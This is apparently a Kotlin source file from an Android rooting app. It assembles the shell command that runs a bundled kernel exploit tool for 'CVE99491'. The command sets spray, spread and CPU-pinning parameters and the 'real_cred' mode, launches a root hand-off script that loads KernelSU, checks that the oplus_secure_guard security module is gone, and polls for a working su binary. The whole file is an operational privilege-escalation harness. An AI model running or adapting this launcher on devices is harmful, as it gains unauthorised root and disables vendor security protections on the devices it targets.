package roro.stellar.yuehong.uhidroot

import roro.stellar.yuehong.shell.WorkbenchSafetyActions
import java.io.File

/**
 * Faithful port of aapplle/uhidroot Cve99491Command + CpuTopology for the bundled
 * upstream precompiled 6.6 UDP tool.
 *
 * The aapplle preset library (assets/uhidroot_profiles/aapplle) is calibrated for this
 * tool: CVE99491_SPRAY_UDP=1, geometry spray_len + 48 >= input_dev_size, and
 * input_handle_events_off = 0 (the UDP payload does not use input_handle.events).
 * Profiles are passed through byte-identical to upstream; syncing upstream means
 * swapping the tool binary and the preset library, not re-deriving geometry.
 *
 * GPL-2.0: the tool binary is an unmodified upstream release built from
 * native/tool/src/tool.c (aapplle/uhidroot 1.4.2); see
 * assets/uhidroot_licenses/aapplle/NOTICE.
 */
internal object AapplleToolCommand {
    const val WORK_DIR = "/data/local/tmp/cve99491"
    private val PACKAGE_NAME = Regex("^[A-Za-z0-9._]+$")

    fun quote(value: String): String = "'" + value.replace("'", "'\\''") + "'"

    /** Default execution core: largest core of the highest-frequency cluster (aapplle CpuTopology). */
    fun primeCore(): Int {
        val online = runCatching { File("/sys/devices/system/cpu/online").readText().trim() }.getOrDefault("")
        val cpus = parseOnline(online).ifEmpty { (0..7).toList() }
        val freqs = cpus.map { cpu ->
            cpu to runCatching {
                File("/sys/devices/system/cpu/cpu$cpu/cpufreq/cpuinfo_max_freq").readText().trim().toLong()
            }.getOrDefault(0L)
        }.filter { it.second > 0L }
        if (freqs.isEmpty()) return cpus.lastOrNull() ?: 0
        val top = freqs.maxOf { it.second }
        return freqs.filter { it.second == top }.map { it.first }.maxOrNull() ?: 0
    }

    private fun parseOnline(raw: String): List<Int> =
        raw.split(',').flatMap { part ->
            val range = part.trim().split('-').mapNotNull { it.toIntOrNull() }
            when (range.size) {
                1 -> range
                2 -> if (range[0] <= range[1]) (range[0]..range[1]).toList() else emptyList()
                else -> emptyList()
            }
        }.distinct().sorted()

    /**
     * Execution command. tool / profile.json / late-load.sh are already staged in [workDir]
     * by the runner (uploaded directly, old inodes unlinked first to avoid ETXTBSY).
     * Env, arguments and post-run checks mirror upstream Cve99491Command.build with
     * safeMode=false and softReboot=false (full manager hand-off via late-load.sh).
     */
    fun build(
        workDir: String,
        managerPackage: String,
        cpu: Int,
        spray: Int = 4096,
        spreadCount: Int = 4096,
        spreadWindowMs: Int = 300,
        ksudPath: String = "",
        safetyPlan: WorkbenchSafetyActions.SafetyPlan = WorkbenchSafetyActions.SafetyPlan(
            safeFlag = false,
            stopRiskdetect = false,
            rmmodGuard = true,
        ),
    ): String {
        require(PACKAGE_NAME.matches(managerPackage)) { "非法管理器包名：$managerPackage" }
        val sb = StringBuilder(1024)
        sb.append("cd ").append(quote(workDir))
        sb.append(" && CVE99491_SPRAY_UDP=1 CVE99491_KEEP_PERMISSIVE=1")
        sb.append(" MGR_PKG=").append(quote(managerPackage))
        // Workbench safety plan, inherited by the tool and its late-load.sh root
        // shell; applied there before any KernelSU late-load.
        sb.append(" YH_SAFE_FLAG=").append(if (safetyPlan.safeFlag) "1" else "0")
        sb.append(" YH_STOP_RISKDETECT=").append(if (safetyPlan.stopRiskdetect) "1" else "0")
        sb.append(" YH_RMMOD_GUARD=").append(if (safetyPlan.rmmodGuard) "1" else "0")
        // The canonical workbench safety script and the workbench-selected ksud
        // hint; late-load.sh runs the script before any KernelSU late-load and
        // prefers the hint over its own fixed-name scan.
        sb.append(" YH_SAFETY_SCRIPT=").append(quote("$workDir/yh_safety.sh"))
        if (ksudPath.isNotBlank()) {
            sb.append(" YH_KSUD_PATH=").append(quote(ksudPath))
        }
        // Keep the explicit log path from upstream Cve99491Command.  The
        // script has the same default, but making it explicit prevents a
        // nested shell/environment change from moving the hand-off evidence.
        sb.append(" CVE99491_SHELL_CMD=")
            .append(quote("OUT=" + quote("$workDir/late-load.txt") + " sh $workDir/late-load.sh"))
        sb.append(" ./tool --mode=real_cred --force-fire")
        sb.append(" --spray ").append(spray.coerceIn(256, 65_536))
        sb.append(" --spread ").append(spreadCount.coerceIn(32, 65_536)).append(' ').append(spreadWindowMs.coerceIn(8, 4_096))
        sb.append(" --cpu ").append(cpu.coerceIn(0, 15))
        sb.append(" --profile ./profile.json")
        sb.append(" --workdir ").append(quote(workDir))
        sb.append("; rc=\$?; echo \"[done] tool rc=\$rc\"; ")
        /* A failed run may leave a parked holder process mapping <workDir>/tool. Never kill it
         * (it holds a kernel-side slot; killing it dangles a pointer and panics). Only warn. */
        sb.append("h=''; for p in \$(pidof tool 2>/dev/null); do ")
        sb.append("[ \"\$(readlink /proc/\$p/exe 2>/dev/null)\" = \"").append(workDir).append("/tool\" ] && h=\"\$h \$p\"; done; ")
        sb.append("if [ -n \"\$h\" ]; then echo \"[warn] 驻留进程仍在(\$h)：请重启手机后再试，不要直接重试\"; fi; ")
        sb.append("if [ \"\$rc\" -ne 0 ]; then echo \"[warn] exploit exited rc=\$rc; continuing hand-off verification\"; fi; ")
        sb.append("warn=0; ")
        sb.append("if [ -d /sys/module/oplus_secure_guard_new ] || [ -d /sys/module/oplus_secure_guard ]; then ")
        sb.append("echo \"[warn] oplus_secure_guard 仍在（已上锁设备上可能杀掉后续进程）\"; warn=1; ")
        sb.append("else echo \"[done] guard 已卸载\"; fi; ")
        sb.append("monkey -p ").append(quote(managerPackage))
        sb.append(" -c android.intent.category.LAUNCHER 1 >/dev/null 2>&1")
        sb.append(" || am start -a android.intent.action.MAIN -c android.intent.category.LAUNCHER -p ")
        sb.append(quote(managerPackage)).append(" >/dev/null 2>&1; ")
        sb.append("k=\$(grep -c ^kernelsu /proc/modules); ")
        sb.append("if [ \"\$k\" -eq 0 ]; then echo \"[warn] kernelsu module not loaded\"; warn=1; ")
        sb.append("else echo \"[done] kernelsu=\$k\"; fi; ")
        sb.append("n=0; while [ \$n -lt 25 ] && [ ! -x /system/bin/su ]; do sleep 1; n=\$((n+1)); done; ")
        sb.append("if [ -x /system/bin/su ]; then echo \"[done] su ready\"; ")
        sb.append("else echo \"[warn] su 未就绪：若管理器里开启了「限制 shell」(shell_su_adb_only)，可能是误报\"; warn=1; fi; ")
        sb.append("if [ \"\$warn\" -ne 0 ]; then exit 4; fi; ")
        sb.append("exit 0")
        return sb.toString()
    }
}
